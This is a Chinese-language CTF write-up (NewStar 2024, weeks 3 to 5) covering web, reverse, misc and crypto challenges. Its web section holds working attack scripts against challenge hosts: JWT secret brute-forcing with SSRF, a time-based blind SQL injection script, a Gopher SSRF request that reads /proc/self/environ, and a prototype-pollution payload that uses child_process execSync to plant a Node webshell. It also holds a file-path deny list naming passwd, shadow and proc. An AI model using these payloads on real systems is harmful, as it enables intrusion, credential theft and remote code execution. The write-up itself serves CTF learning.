            <a href="/admin">Go to admin panel</a>
            <img src="/2.png">
            {% else %}
            <img src="/1.png">
            {% endif %}
        </body>
        </html>
    ''', text=text, logged_in=logged_in, user=data.get('user'))

@app.route('/admin')
def admin():
    try:
        token = request.cookies.get('token')
        if verify_token(token) != True:
            return verify_token(token)
        resp_text = render_template_string(r'''
            <!DOCTYPE html>
            <html>
            <head>
                <title>Admin Panel</title>
            </head>
            <body>
                <h1>Admin Panel</h1>
                <p>GET Server Info from api:</p>
                <input type="input" value={{api_url}} id="api" readonly>
                <button onclick=execute()>Execute</button>
                <script>
                    function execute() {
                        fetch("{{url}}/execute?api_address="+document.getElementById("api").value,
                                      {credentials: "include"}
                                      ).then(res => res.text()).then(data => {
                            document.write(data);
                        });
                    }
                </script>
            </body>
            </html>
        ''', api_url=request.host_url+"/api", url=request.host_url)
        resp = make_response(resp_text)
        resp.headers['Access-Control-Allow-Credentials'] = 'true'
        return resp
    except:
        return make_response("Token is invalid!<br><img src='/3.png'>", 401)

@app.route('/execute')
def execute():
    token = request.cookies.get('token')
    if verify_token(token) != True:
        return verify_token(token)
    api_address = request.args.get("api_address")
    if not api_address:
        return make_response("No api address!", 400)
    response = requests.get(api_address, cookies={'token': token})
    return response.text

@app.route("/api")
def api():
    token = request.cookies.get('token')
    if verify_token(token) != True:
        return verify_token(token)
    resp = make_response(f"Server Info: {os.popen('uname -a').read()}")
    resp.headers['Access-Control-Allow-Credentials'] = 'true'
    return resp

@app.route("/<path:file>")
def static_file(file):
    print(file)
    restricted_keywords = ["proc", "env", "passwd", "shadow", "hosts", "sys", "log", "etc",
                           "bin", "lib", "tmp", "var", "run", "dev", "home", "boot"]
    if any(keyword in file for keyword in restricted_keywords):
        return make_response("STOP!", 404)
    if not os.path.exists("./static/" + file):
        return make_response("Not found!", 404)
    return send_file("./static/" + file)

if __name__ == '__main__':
    app.run(host="0.0.0.0",port=5000)
```

简单的审计一下代码

密码的登陆是uuid

```python
base_key = str(uuid.uuid4()).split("-")
secret_key = get_random_number_string(6)
admin_pass = "".join([ _ for _ in base_key])
```

同时限制了登录次数,所以不能直接fuzz爆破

```python
if failure_count >= 100:
            return make_response("You have tried too many times! Please restart the service!", 403)
        data = jwt.decode(token, secret_key, algorithms=["HS256"])
        if data.get('user') != 'admin':
            failure_count += 1
```

伪造需要secret_key，

```python
users = {
    'admin': admin_pass,
    'amiya': "114514"
}
```

本段代码我们可以知道一个有效账户 `amiya`，密码 `114514`，通过发包登录，我们可以获得一个有效的 `token`，据此能在本地认证签名 `secret_key` 的有效性,爆破出 `secret_key`，然后查看登录后的逻辑：

前端请求 `/execute` 指定 `api_address`，而 `api_address` 可控且没有校验，存在 SSRF 漏洞。

利用 `/execute` 路由的 SSRF 漏洞让服务器自己访问

```python
import time
import requests
import jwt
import sys

url = "http://39.106.48.123:19369/"

def get_number_string(number, length):
    return f"{number:0{length}}"

LENGTH = 6
try:
    response = requests.post(url + "login", data={"username": "amiya", "password": "114514"})
    response.raise_for_status()
    token = response.cookies.get("token")

    if not token:
        sys.exit(1)

except requests.RequestException:
    sys.exit(1)

for i in range(1000000):
    secret_key = get_number_string(i, LENGTH)
    try:
        decoded = jwt.decode(token, secret_key, algorithms=["HS256"])
        break
    except jwt.exceptions.InvalidSignatureError:
        continue

fake_token = jwt.encode({'user': 'admin', 'exp': int(time.time()) + 600}, secret_key)

try:
    flag_response = requests.get(url + "execute?api_address=http://localhost:5001/fl4g", cookies={"token": fake_token})
    flag_response.raise_for_status()
    print(flag_response.text)
except requests.RequestException:
    pass
```

## Re

### PangBai 过家家（3）

大概流程参照[Pyinstaller打包exe的反编译——LitCTF 2024（公开赛道）ezpython！！！！！ - demo41 - 博客园 (cnblogs.com)](https://www.cnblogs.com/demo41/p/18226496)

首先把exe进行解包变成pyc文件，用这个项目，或者有在线网站

[extremecoders-re/pyinstxtractor: PyInstaller Extractor (github.com)](https://github.com/extremecoders-re/pyinstxtractor)，得到同名的pyc，然后再找个网站反编译文件

[反编译](https://pylingual.io/view_chimera?identifier=f63fac43765afc0144c06a74f7b63067d41bad9a413bc7f0369948c9ea30fd9f)，得到源码

```python
# Decompiled with PyLingual (https://pylingual.io)
# Internal filename: NotNormalExe.py
# Bytecode version: 3.12.0rc2 (3531)
# Source timestamp: 1970-01-01 00:00:00 UTC (0)

import sys
print('Welcome to NewStar~')
print('Please input the flag:')
enc = [40, 9, 22, 52, 15, 56, 66, 71, 111, 121, 90, 33, 18, 40, 3, 13, 80, 28, 65, 68, 83, 88, 34, 86, 5, 12, 35, 82, 67, 3, 17, 79]
key = 'NewStar2024'
input = input('> ')
if len(input) != len(enc):
    print('Wrong flag, try again!')
    sys.exit(0)
for i in range(len(input)):
    if enc[i] != ord(input[i]) ^ ord(key[i % len(key)]):
        print('Wrong flag, try again!')
        sys.exit(0)
print('Correct flag!')
```

解密得到flag

```python
# Given encrypted values
enc = [40, 9, 22, 52, 15, 56, 66, 71, 111, 121, 90, 33, 18, 40, 3, 13, 80, 28, 65, 68, 83, 88, 34, 86, 5, 12, 35, 82, 67, 3, 17, 79]
key = 'NewStar2024'

# Decrypting the flag
flag = []
for i in range(len(enc)):
    # Compute the corresponding character
    char = chr(enc[i] ^ ord(key[i % len(key)]))
    flag.append(char)

# Join the list into a string
decrypted_flag = ''.join(flag)
print('Decrypted flag:', decrypted_flag)
#  flag{Y0u_Know_Py1nstall3r_W311!}
```

## Misc

### BGM坏了吗？

用aud检测一下，在最后十秒内有电话播音，可以提取这段音频，用工具得到

![38](./images/39.webp)

### AmazingGame

jeb直接秒，游戏挺好玩的，base64解密

![39](./images/40.webp)

### OSINT-MASTER

飞机定位可以看到是B-2419,查一下飞机的航班的飞行时间定位具体航班

![41](./images/41.webp)

看一下对应的航班

![40](./images/42.webp)

根据图片下面有个弯道河简单定位一下是济宁市

flag{MU5156_济宁市}

### ez_jai

测试了一会发现了花括号可以用`<%%>`进行绕过

```c
void user_code() <%
    printf("Hello, World!");
%>
```

![43](./images/43.webp)

## Crypto

### 故事新编1

先解密维吉尼亚密码，根据后面的无序尾猜测位数

![42](./images/44.webp)

得到之后一直在尝试但是一直没解出来，明显是出题人问题，有存在一个换行符

```python
from hashlib import md5
zen1  = '''
BEAUTIFUL IS BETTER THAN UGLY.
EXPLICIT IS BETTER THAN IMPLICIT.
SIMPLE IS BETTER THAN COMPLEX.
COMPLEX IS BETTER THAN COMPLICATED.
FLAT IS BETTER THAN NESTED.
SPARSE IS BETTER THAN DENSE.
FLAGA IS VEGENERE
READABILITY COUNTS.
SPECIAL CASES AREN'T SPECIAL ENOUGH TO BREAK THE RULES.
ALTHOUGH PRACTICALITY BEATS PURITY.
ERRORS SHOULD NEVER PASS SILENTLY.
UNLESS EXPLICITLY SILENCED.

'''
key1 = "SUBTITUTION"
def enc1(plaintext, key):
    def shift_char(c, k):
        return chr(((ord(c) - ord('A') + (ord(k) - ord('A'))) % 26) + ord('A'))

    plaintext = plaintext.upper()
    key = key.upper()
    ciphertext = []
    key_index = 0

    for char in plaintext:
        if char.isalpha():
            ciphertext.append(shift_char(char, key[key_index % len(key)]))
            key_index += 1
        else:
            ciphertext.append(char)

    return ''.join(ciphertext)
print('enc = \'\'\'' + enc1(zen1, key1)+'\'\'\'')
flag = b'flag{'+md5(zen1.encode()).hexdigest().encode()+b'}'
print(flag)
```

### 故事新编2

参照1也是先解再解

```python
from hashlib import md5
zen2 = '''
IN THE FACE OF AMBIGUITY, REFUSE THE TEMPTATION TO GUESS.
THERE SHOULD BE ONE-- AND PREFERABLY ONLY ONE --OBVIOUS WAY TO DO IT.
ALTHOUGH THAT WAY MAY NOT BE OBVIOUS AT FIRST UNLESS YOU'RE DUTCH.
NOW IS BETTER THAN NEVER.
ALTHOUGH NEVER IS OFTEN BETTER THAN RIGHT NOW.
IF THE IMPLEMENTATION IS HARD TO EXPLAIN, IT'S A BAD IDEA.
IF THE IMPLEMENTATION IS EASY TO EXPLAIN, IT MAY BE A GOOD IDEA.

'''
key2 ='supersubtitution'
dict1 = {'A': 0, 'B': 1, 'C': 2, 'D': 3, 'E': 4,
         'F': 5, 'G': 6, 'H': 7, 'I': 8, 'J': 9,
         'K': 10, 'L': 11, 'M': 12, 'N': 13, 'O': 14,
         'P': 15, 'Q': 16, 'R': 17, 'S': 18, 'T': 19,
         'U': 20, 'V': 21, 'W': 22, 'X': 23, 'Y': 24, 'Z': 25}

dict2 = {0: 'A', 1: 'B', 2: 'C', 3: 'D', 4: 'E',
         5: 'F', 6: 'G', 7: 'H', 8: 'I', 9: 'J',
         10: 'K', 11: 'L', 12: 'M', 13: 'N', 14: 'O',
         15: 'P', 16: 'Q', 17: 'R', 18: 'S', 19: 'T',
         20: 'U', 21: 'V', 22: 'W', 23: 'X', 24: 'Y', 25: 'Z'}

def generate_key(message, key):
    for i in range(len(message)):
        if message[i].isalpha() == False:
            pass
        else:
            key += message[i]
    return key
def enc2(message, key):
    message = message.upper()
    key = key.upper()
    key_new = generate_key(message, key)
    cipher_text = ''
    i = 0
    for letter in message:
        if letter.isalpha():
            x = (dict1[letter]+dict1[key_new[i]]) % 26
            i += 1
            cipher_text += dict2[x]
        else:
            cipher_text += letter
    return cipher_text
print('enc = \'\'\'' + enc2(zen2, key2)+'\'\'\'')
flag = b'flag{'+md5(zen2.encode()).hexdigest().encode()+b'}'
print(flag)
```

# week4

## web

### blindsql2

其实我的week3就是对的只是默认不匹配除`_`的字符导致我以为爆出来的表只有一个，现在上一下这周的脚本吧，f脚本需要多跑几次才能出准确的flag

```python
import time
import requests
import string
dicts = string.ascii_letters + string.digits + "_"+"-"+"{"+"}"+","
flag = ''
url = 'http://eci-2ze1c97lhjoq1bd4ebwl.cloudeci1.ichunqiu.com/'
def get_flag_char(index):
    for char in dicts:
        #payload = f"-1'||(if(mid((select(group_concat(table_name))from(information_schema.tables)where(table_schema)like(database())),{index},1)like('{char}'),sleep(0.5),0))#"
        #payload = f"-1'||(if(mid((select(group_concat(column_name))from(information_schema.columns)where(table_name)like(\'secrets\')),{index},1)like('{char}'),sleep(0.5),0))#"
        # id,secret_key,secret_value
        #最终情况: i_want_a_girlfriend_i_want_to_beWa_good_ctfer_flag__b_cbb___b_f
        payload = f"-1'||(if(mid((select(group_concat(secret_value))from(secrets)where((secret_value)like('flag%'))),{index},1)like('{char}'),sleep(0.5),0))#"
        #flag{2b4cbb60-b6ff-4e2f-ab20-e9c5bc964f91}
        #flag{2b4cbb60-b6ff-4e2f-ab20-e9c5b1364f91}
        #flag{2b4cbb60-b6ff-4e2f-ab20-e9c5b1964f91}
        params = {'student_name': payload}
        try:
            start_time = time.time()
            r = requests.get(url=url, params=params)
            end_time = time.time()
            sub = end_time - start_time
            if sub >= 0.5:
                return char
        except requests.RequestException as e:
            print(f"请求失败: {e}")
    return None

for i in range(1, 64):
    char = get_flag_char(i)
    if char:
        flag += char
        print(f"当前情况: {flag}")
    else:
        print("已结束")
        break
print(f"最终情况: {flag}")
```

### chocolate

开头直接dirsearch扫了一遍

![44](./images/45.webp)

第一层数字截断绕过

![45](./images/46.webp)

第二层md5

![46](./images/47.webp)

```python
import hashlib

# 要寻找的前五位哈希
target_prefix = '8031b'

# 从这里开始你可以定义要搜索的范围
for i in range(10000000):  # 你可以根据需要调整这个范围
    next_level = str(i)  # 可以尝试其他类型的输入
    # 计算 MD5 哈希
    if hashlib.md5(next_level.encode()).hexdigest().startswith(target_prefix):
        print(f'找到的值: {next_level}')
        break
    else:
        print("no")
```

第三层大小写绕过bp发包

![47](./images/48.webp)

最后一层直接bpfuzz一下

![48](./images/49.webp)

### ezcmsss(复现)

用dir扫目录可以发现有www.zip，下载下来里面有后台管理的账户和密码`admin_name=jizhicms1498 & admin_pass=4oP4fB51r5`

后台界面在`admin.php`里登入后台，发现 jizhicms v1.9.5 有一个管理界面的任意文件下载漏洞，插件里面只有一个不能出网，~~我到这里当时就卡住了~~实际流程是需要在将`.zip`文件上传到题目容器里，然后通过任意文件下载漏洞本地下载解压

其中的一种是在`栏目管理-栏目列表-新增栏目`中增加附件，上传构造好的php🐎的压缩包

上传的时候bp截取然后获取压缩包的内容

![50](./images/50.webp)

```markdown
/static/upload/file/20241104/1730714912409405.zip
```

然后就可以按照网上泄露的漏洞来打了

![51](./images/51.webp)

`filepath`的参数随意，然后把刚才抓到的zip路径贴上去

然后对文件进行解压

![52](./images/52.webp)

最后跟进`/A/exts/ma.php`进行命令执行

![53](./images/53.webp)

没注意群里的提醒是不出网的，一直在想着出网，解题思路和我想的基本一致。

### 隐藏的密码(复现)

java还没会，学一下。找不到密码目录扫描

![54](./images/54.webp)

可以扫到 `env` 和 `jolokia` 端点

![55](./images/55.webp)

可以找到 `caef11.passwd` 属性是隐藏的

![56](./images/56.webp)

读到密码后，根据题目描述和属性的名字可得用户名为 `caef11`

通过写定时任务（计划任务）的方式，以 flag 为文件名在根目录创建新文件，通过 `ls` 查看 flag

```markdown
*/1 * * * * root cat /flag | xargs -I {} touch /{}
```

具体就不会写了，不会java的有苦头了，之后有空一定学。

### PangBai 过家家（4）(复现)

hint:You just need to read main.go for solving this challenge.

直接定位`main.go`文件，前端在/eye路由上存在模板注入，定位一下关键代码

```go
tmplStr := strings.Replace(string(content), "%s", input, -1)
	tmpl, err := template.New("eye").Parse(tmplStr)

// render template
	helper := Helper{User: user, Config: config}
	err = tmpl.Execute(w, helper)
```

将 `content` 中的所有 `"%s"` 替换为 `input` 字符串，从而生成最终的模板字符串 `tmplStr`

定义并实例化 `Helper` 结构体，将 `user` 和 `config` 数据结构传入，用于后续的模板渲染。这个 `Helper` 结构体充当模板中的数据源

`Execute` 方法用于将 `helper` 中的数据渲染进模板 `tmpl` 中，并输出到 `w`（例如 `http.ResponseWriter`）。这里会将 `helper` 中的字段（如 `User`、`Config` 等）渲染到模板中被占位符引用的位置。

引用官方的解释

```markdown
tmpl.Execute 函数用于将 tmpl 对象中的模板字符串进行渲染，第一个参数传入的是一个 Writer 对象，后面是一个上下文，在模板字符串中，可以使用 {{ . }} 获取整个上下文，或使用 {{ .A.B }} 进行层级访问。若上下文中含有函数，也支持 {{ .Func "param" }} 的方式传入变量。并且还支持管道符运算。

在本题中，由于 utils.go 定义的 Stringer 对象中的 String 方法，对继承他的每一个 struct，在转换为字符串时都会返回 [struct]，所以直接使用 {{ . }} 返回全局的上下文结构会返回 [struct].
```

在/eye路由下，可以追溯`Helper`和`Config`两个结构体，可以尝试获取Jwt

![61](./images/57.webp)

```markdown
AYZowY3EtOmSZpn3Zh0TaGCMY72SMDSr2LvK5a3zYc7OD2cNpN0KkvnsClLkLJ95
```

然后看另外一个路由/favorite

```go
func routeFavorite(w http.ResponseWriter, r *http.Request) {

	if r.Method == http.MethodPut {

		// ensure only localhost can access
		requestIP := r.RemoteAddr[:strings.LastIndex(r.RemoteAddr, ":")]
		fmt.Println("Request IP:", requestIP)
		if requestIP != "127.0.0.1" && requestIP != "[::1]" {
			w.WriteHeader(http.StatusForbidden)
			w.Write([]byte("Only localhost can access"))
			return
		}

		token, _ := r.Cookie("token")

		o, err := validateJwt(token.Value)
		if err != nil {
			w.Write([]byte(err.Error()))
			return
		}

		if o.Name == "PangBai" {
			w.WriteHeader(http.StatusAccepted)
			w.Write([]byte("Hello, PangBai!"))
			return
		}

		if o.Name != "Papa" {
			w.WriteHeader(http.StatusForbidden)
			w.Write([]byte("You cannot access!"))
			return
		}

		body, err := ioutil.ReadAll(r.Body)
		if err != nil {
			http.Error(w, "error", http.StatusInternalServerError)
		}
		config.SignaturePath = string(body)
		w.WriteHeader(http.StatusOK)
		w.Write([]byte("ok"))
		return
	}
```

网页的右下角是个文件读的结果，文件路径默认为 `config.SignaturePath` 即 `./sign.txt` 的内容。

代码说明了如果是`PUT`请求可以进入修改`config.SignaturePath` 的值，但是需要让name值为`Papa`才能进行

这里先构造一个jwt伪造(注意密钥不要带多余的空格)

![65](./images/58.webp)

于是解题思路：利用泄露的 `JwtKey` 伪造 Cookie，对 `/favorite` 发起 PUT 请求以修改 `config.SignaturePath`，然后访问 `/favorite` 获取文件读的内容。同时题目还给了限制必须来自`127.0.0.1`

定位代码

```go
func (c Helper) Curl(url string) string {
	fmt.Println("Curl:", url)
	cmd := exec.Command("curl", "-fsSL", "--", url)
	_, err := cmd.CombinedOutput()
	if err != nil {
		fmt.Println("Error: curl:", err)
		return "error"
	}
	return "ok"
}
```

定义了一个名为 `Curl` 的方法，它属于 `Helper` 结构体，并通过调用 `curl` 命令去访问指定的 URL。它的主要功能是发送一个 HTTP 请求并返回结果。`--` 的存在，我们没有办法进行任何命令注入或选项控制，但 curl 命令并不是只能发起 HTTP 请求，它也支持其它很多的协议，例如 FTP、Gopher 等，其中 Gopher 协议能满足我们的要求。

![62](./images/59.webp)

```markdown
PUT /favorite HTTP/1.1
Host: localhost:8000
Content-Type: text/plain
Cookie: token=
Content-Length: 18

/proc/self/environ
```

然后构造 PUT 请求原始报文，Body 内容为想要读取的文件内容，这里读取环境变量

![63](./images/60.webp)

读取之后前去可以查看flag

![64](./images/61.webp)

### ezpollute(复现)

看一下部署文件Node.js 版本为 16，使用了 `node-dev` 热部署启动

在`index.js`里面的`/config`路由下存在`merge`,大概率存在原生链污染

```js
try {
        finalConfig = clone(defaultWaterMarkConfig)
        merge(finalConfig, userConfig)
        fs.writeFileSync(path.join(__dirname, 'uploads', userID, 'config.json'), JSON.stringify(finalConfig))
        ctx.body = {
            code: 1,
            msg: 'Config updated successfully',
        }
    } catch (e) {
        ctx.body = {
            code: 0,
            msg: 'Some error occurred',
        }
    }
```

```js
const { clone, merge } = require('./utils/merge')
```

`merge` 函数在 `/util/merge.js` 中，跳过名为 `__proto__` 的属性，以防止原型链污染漏洞；跳过值为空字符串 `""` 的属性。但我们可以通过 `constructor.prototype` 来绕过限制(`constructor.prototype` 是对象的一个属性，可以用来访问并修改对象的原型。)

```js
# merge.js
for (let key in source) {
        if (key === "__proto__") continue
        if (source[key] === "") continue
        if (isObject(source[key]) && key in target) {
            target[key] = merge(target[key], source[key]);
        } else {
            target[key] = source[key];
        }
    }
```

`/process` 路由调用了 `fork`，创建了一个 JavaScript 子进程用于水印添加

```js
 try {
        await new Promise((resolve, reject) => {

            const proc = fork(PhotoProcessScript, [userDir], { silent: true })

            proc.on('close', (code) => {
                if (code === 0) {
                    resolve('success')
                } else {
                    reject(new Error('An error occurred during execution'))
                }
            })

            proc.on('error', (err) => {
                reject(new Error(`Failed to start subprocess: ${err.message}`))
            })
        })
        ctx.body = {
            code: 1,
            msg: 'Photos processed successfully',
        }
    }
```

可以污染 `NODE_OPTIONS` 和 `env`，在 `env` 中写入恶意代码，`fork` 在创建子进程时就会首先加载恶意代码，从而实现 RCE,但题目不出网，所以需要换一种写法

这种写法在复现的时候没打通，按道理是可以的因为有root权限

```js
{"constructor": {"prototype": {"NODE_OPTIONS": "--require /proc/self/environ", "env": { "EVIL":"console.log(require(\"child_process\").execSync(\"cp /flag static/script.js\").toString())//"}}}}
```

官p的思路差不多写个shell进去

```python
import requests
import re
import base64
from time import sleep

url = "http://url:port"

# 获取 token
# 随便发送点图片获取 token
files = [
    ('images', ('anno.png', open('./1.png', 'rb'), 'image/png')),
    ('images', ('soyo.png', open('./2.png', 'rb'), 'image/png'))
]
res = requests.post(url + "/upload", files=files)
token = res.headers.get('Set-Cookie')
match = re.search(r'token=([a-f0-9\-\.]+)', token)
if match:
    token = match.group(1)
    print(f"[+] token: {token}")
headers = {
    'Cookie': f'token={token}'
}

# 写入 WebShell
webshell = """
const Koa = require('koa')
const Router = require('koa-router')
const app = new Koa()
const router = new Router()

router.get("/webshell", async (ctx) => {
    const {cmd} = ctx.query
    res = require('child_process').execSync(cmd).toString()
    return ctx.body = {
        res
    }
})

app.use(router.routes())
app.listen(3000, () => {
    console.log('http://127.0.0.1:3000')
})
"""

# 将 WebShell 内容 Base64 编码
encoded_webshell = base64.b64encode(webshell.encode()).decode()

# Base64 解码后写入文件
payload = {
    "constructor": {
        "prototype": {
            "NODE_OPTIONS": "--require /proc/self/environ",
            "env": {
                "A": f"require(\"child_process\").execSync(\"echo {encoded_webshell} | base64 -d > /app/index.js\")//"
            }
        }
    }
}

# 原型链污染
requests.post(url + "/config", json=payload, headers=headers)

# 触发 fork 实现 RCE
try:
    requests.post(url + "/process", headers=headers)
except Exception as e:
    pass

sleep(2)
# 访问有回显的 WebShell
res = requests.get(url + "/webshell?cmd=cat /flag")
print(res.text)
```

## misc

### 扫码领取flag

hint看一下里面base64解密，另外一个图片crc爆破一下得到二维码，搜索一下对应的二维码种类得到flag

## crypto

### 圣石匕首

```python
import gmpy2
from sage.all import *

# Parameters
beta = 0.37
delta = 0.01
e = 3668637434348843171145584606519031375027610199908169273169275927238735031431533260375377791001464799116453803408104076615710166171199990283470548282669948353598733020244755959461974603778630346457439345913209321194112256348302765254052193562603687450740346132207444615610078198488883539133291840346099727880587092122957231085658576850601488737629051252914095889313671875244094452330062619943781809984690384476868543570724769198985172300665613239047649089399919032152539462701309393130614829962670866062380816370571057536421400102100259975636785825540933280194583888638501981649650640939392658268133881679239293596283
N = 9748523098652101859947730585916490335896800943242955095820326993765071194474558998322598145898741779502734772138283011560029368500998354183150180904846368209977332058847768859238711047784703104535311583123388923571789764758869419482184613566672922481672444028753365755071127320541645016370072493604532087980626825687519083734367691341907014061379844209864141989961751681235215504772582878202048494707090104738899927036896915997556102574747166491969027546256022019959716418675672979328622656831990050058120299353807110233202113906317969377201045402271911946244076903611612303290556012512559696538977841061277173754331
c = 5374936627659221745209010619827617207565185520404653329184605916859755641352457088986635357806048863755173540232471505333583684733535121482637476692432365062808450583470788320547816186936317927449796090525477205337038591439577855884910604383190932340306435201976465543731935147881754136301375206828970248293731391543905441514528959500307972606931927112031018356411970001312995489429650903529877904694901310020882390008248466887950986326522740278880600110217817950511478637493101027659292006016454642135508207492151610829525082829566392116546434101694921106423469015683277992978077101831969525458693031031468092418427

# Calculate n and m
n = round((1-2*beta-2*delta)/((1-beta)**2-2*delta-beta), 6)
m = (1-beta) * n
print(f"m = {m}, n = {n}")

# Round n up to the nearest integer and convert m to an integer
n = int(n + 1)
m = int(m)

# Calculate X and Y
X = int(pow(N, delta))
Y = int(pow(N, delta+beta))

# Set up the polynomial ring
Z.<x,y> = ZZ[]

# Create the lattice
L = Matrix(ZZ, n, n)
f = e*x - y
for i in range(n):
    g = list(N**max(0,m-i) * x**(n-1-i) * f**i)
    for j in range(len(g)):
        L[i,j] = g[j][0] * X**(n-1-j) * Y**j

# Apply LLL algorithm
L = L.LLL()[0]

# Reconstruct the polynomial
coeff = []
for i in range(n):
    coeff.append((L[i]//(X**(n-1-i)*Y**i), f'x**{n-1-i}*y**{i}'))
s = '+'.join([f'{c[0]}*{c[1]}' for c in coeff])
f = eval(s)

# Factor the polynomial
factored_f = f.factor()
print("Factored polynomial:", factored_f)

# Extract the linear factor (if exists)
linear_factor = next((factor for factor, _ in factored_f if factor.degree() == 1), None)

if linear_factor:
    # Extract k and dp from the linear factor
    k = abs(linear_factor.coefficients()[0]) + 1
    dp = abs(linear_factor.coefficients()[1])

    # Calculate p and q
    p = (e * dp - 1) // k + 1
    q = N // p

    print(f"Possible p: {p}")
    print(f"Possible q: {q}")

    # Verify if p and q are correct
    if p * q == N:
        print("Successfully factored N!")

        # Calculate private key d
        phi = (p - 1) * (q - 1)
        d = int(gmpy2.invert(e, phi))

        print(f"Private key d: {d}")

        # Decrypt the message
        m = pow(c, d, N)
        plaintext = bytes.fromhex(hex(m)[2:])
        print("Decrypted message:", plaintext)
    else:
        print("Failed to factor N correctly.")
else:
    print("No linear factor found. The attack might have failed.")
```

### 欧拉欧拉！！

发现对n可以直接用factordb分解

```python
from Crypto.Util.number import *

p = 1523365295049608852447528761114036169506740936697335552555682720997896170562682523843468707748630306876516559528314335864164090878934605899152321495370201
n = 18104347461003907895610914021247683508445228187648940019610703551961828343286923443588324205257353157349226965840638901792059481287140055747874675375786201782262247550663098932351593199099796736521757473187142907551498526346132033381442243277945568526912391580431142769526917165011590824127172120180838162091
e = 65537
c = 14859652090105683079145454585893160422247900801288656111826569181159038438427898859238993694117308678150258749913747829849091269373672489350727536945889312021893859587868138786640133976196803958879602927438349289325983895357127086714561807181967380062187404628829595784290171905916316214021661729616120643997

q = n // p

if not isPrime(q):
    print("q 不是素数，检查输入")
else:
    print(f"找到 q: {q}")
    phi_n = (p - 1) * (q - 1)
    d = inverse(e, phi_n)
    m = pow(c, d, n)
    flag = long_to_bytes(m)
    print("flag =", flag)
```

# week5

## crypto

### RSA？cmd5！

得到的MD5值去cmd5的网址可以直接出，然后继续解密即可

```python
from Crypto.Util.number import *
from gmpy2 import *
import hashlib

# 给定的密文和签名
c = 119084320846787611587774426118526847905825678869032529318497425064970463356147909835330423466179802531093233559613714033492951177656433798856482195873924140269461792479008703758436687940228268475598134411304167494814557384094637387369282900460926092035234233538644197114822992825439656673482850515654334379332
s = 5461514893126669960233658468203682813465911805334274462134892270260355037191167357098405392972668890146716863374229152116784218921275571185229135409696720018765930919309887205786492284716906060670649040459662723215737124829497658722113929054827469554157634284671989682162929417551313954916635460603628116503
n = 139458221347981983099030378716991183653410063401398496859351212711302933950230621243347114295539950275542983665063430931475751013491128583801570410029527087462464558398730501041018349125941967135719526654701663270142483830687281477000567117071676521061576952568958398421029292366101543468414270793284704549051
e = 65537

def get_MD5(m0):
    md5_object = hashlib.md5(m0.encode())
    md5_result = md5_object.hexdigest()
    return md5_result

def get_s(m0, d0, n0):
    hm0 = get_MD5(m0)
    hm1 = bytes_to_long(hm0.encode())
    s0 = pow(hm1, d0, n0)
    return s0

def rsa_encode(m0, e0, n0):
    m1 = bytes_to_long(m0.encode())
    c0 = pow(m1, e0, n0)
    return c0

def get_flag(m0):
    flag = 'flag{th1s_1s_my_k3y:' + m0 + '0x' + hashlib.sha256(m0.encode()).hexdigest() + '}'
    return flag

def recover_message_from_signature():
    """通过签名恢复MD5值"""
    recovered_md5_int = pow(s, e, n)
    recovered_md5 = long_to_bytes(recovered_md5_int).decode()
    print(f"Recovered MD5: {recovered_md5}")
    return recovered_md5

def verify_message(message):
    """验证消息的正确性"""
    # 验证MD5
    calculated_md5 = get_MD5(message)
    recovered_md5 = "86133884de98baada58a8c4de66e15b8"

    print("\nVerification results:")
    print(f"Message: {message}")
    print(f"Calculated MD5: {calculated_md5}")
    print(f"Expected MD5:   {recovered_md5}")
    print(f"MD5 Match: {calculated_md5 == recovered_md5}")

    # 计算签名验证
    hm1 = bytes_to_long(calculated_md5.encode())
    verify_result = pow(s, e, n)
    print(f"Signature verification: {verify_result == hm1}")

    return calculated_md5 == recovered_md5

def main():
    # Step 1: 从签名中恢复MD5
    print("Step 1: Recovering MD5 from signature...")
    recovered_md5 = recover_message_from_signature()

    # Step 2: 我们已知消息是 "adm0n12"
    message = "adm0n12"
    print(f"\nStep 2: Using known message: {message}")

    # Step 3: 验证消息
    print("\nStep 3: Verifying message...")
    if verify_message(message):
        # Step 4: 生成flag
        print("\nStep 4: Generating flag...")
        flag = get_flag(message)
        print("\nFinal Flag:")
        print(flag)

        # Step 5: 额外验证 - 检查密文
        print("\nStep 5: Additional verification...")
        test_c = rsa_encode(flag, e, n)
        print(f"Ciphertext match: {test_c == c}")
    else:
        print("Message verification failed!")

if __name__ == "__main__":
    main()
```

### easy_ecc

```python
from Crypto.Util.number import *
from sage.all import * # type: ignore

# Given parameters
p = 64408890408990977312449920805352688472706861581336743385477748208693864804529
a = 111430905433526442875199303277188510507615671079377406541731212384727808735043
b = 89198454229925288228295769729512965517404638795380570071386449796440992672131
k = 86388708736702446338970388622357740462258632504448854088010402300997950626097

# Given ciphertext points
c1_x = 10968743933204598092696133780775439201414778610710138014434989682840359444219
c1_y = 50103014985350991132553587845849427708725164924911977563743169106436852927878
c2_x = 16867464324078683910705186791465451317548022113044260821414766837123655851895
c2_y = 35017929439600128416871870160299373917483006878637442291141472473285240957511

# Given encrypted message parts
c_left = 15994601655318787407246474983001154806876869424718464381078733967623659362582
c_right = 3289163848384516328785319206783144958342012136997423465408554351179699716569

# Initialize the elliptic curve
E = EllipticCurve(GF(p), [a,b])

# Convert points to curve points
C1 = E(c1_x, c1_y)
C2 = E(c2_x, c2_y)

# Decrypt the message point
M = C1 - k*C2

# Get the original message coordinates
m_x = M[0]
m_y = M[1]

# Convert to GF(p) elements
F = GF(p)
m_x = F(m_x)
m_y = F(m_y)

# Calculate multiplicative inverse
m_x_inv = 1/m_x
m_y_inv = 1/m_y

# Recover the flag parts using multiplicative inverse
flag_left = c_left * m_x_inv
flag_right = c_right * m_y_inv

# Convert to bytes
flag_left = long_to_bytes(int(flag_left))
flag_right = long_to_bytes(int(flag_right))

# Print the result
print("Recovered flag:", flag_left + flag_right)
```

### 没e也能玩

```python
from Crypto.Util.number import *
from gmpy2 import *

def solve_rsa_crt(c, p, q, dp, dq):
    # Calculate q_inv = q^(-1) mod p
    q_inv = int(invert(q, p))

    # Calculate message parts using CRT
    m1 = pow(c, dp, p)
    m2 = pow(c, dq, q)

    # Use CRT to combine results
    h = (q_inv * (m1 - m2)) % p
    m = m2 + h * q

    return m

# Given values
c = 312026920216195772014255984174463085443866592575942633449581804171108045852080517840578408476885673600123673447592477875543106559822653280458539889975125069364584140981069913341705738633426978886491359036285144974311751490792757751756044409664421663980721578870582548395096887840688928684149014816557276765747135567714257184475027270111822159712532338590457693333403200971556224662094381891648467959054115723744963414673861964744567056823925630723343002325605154661959863849738333074326769879861280895388423162444746726568892877802824353858845944856881876742211956986853244518521508714633279380808950337611574412909
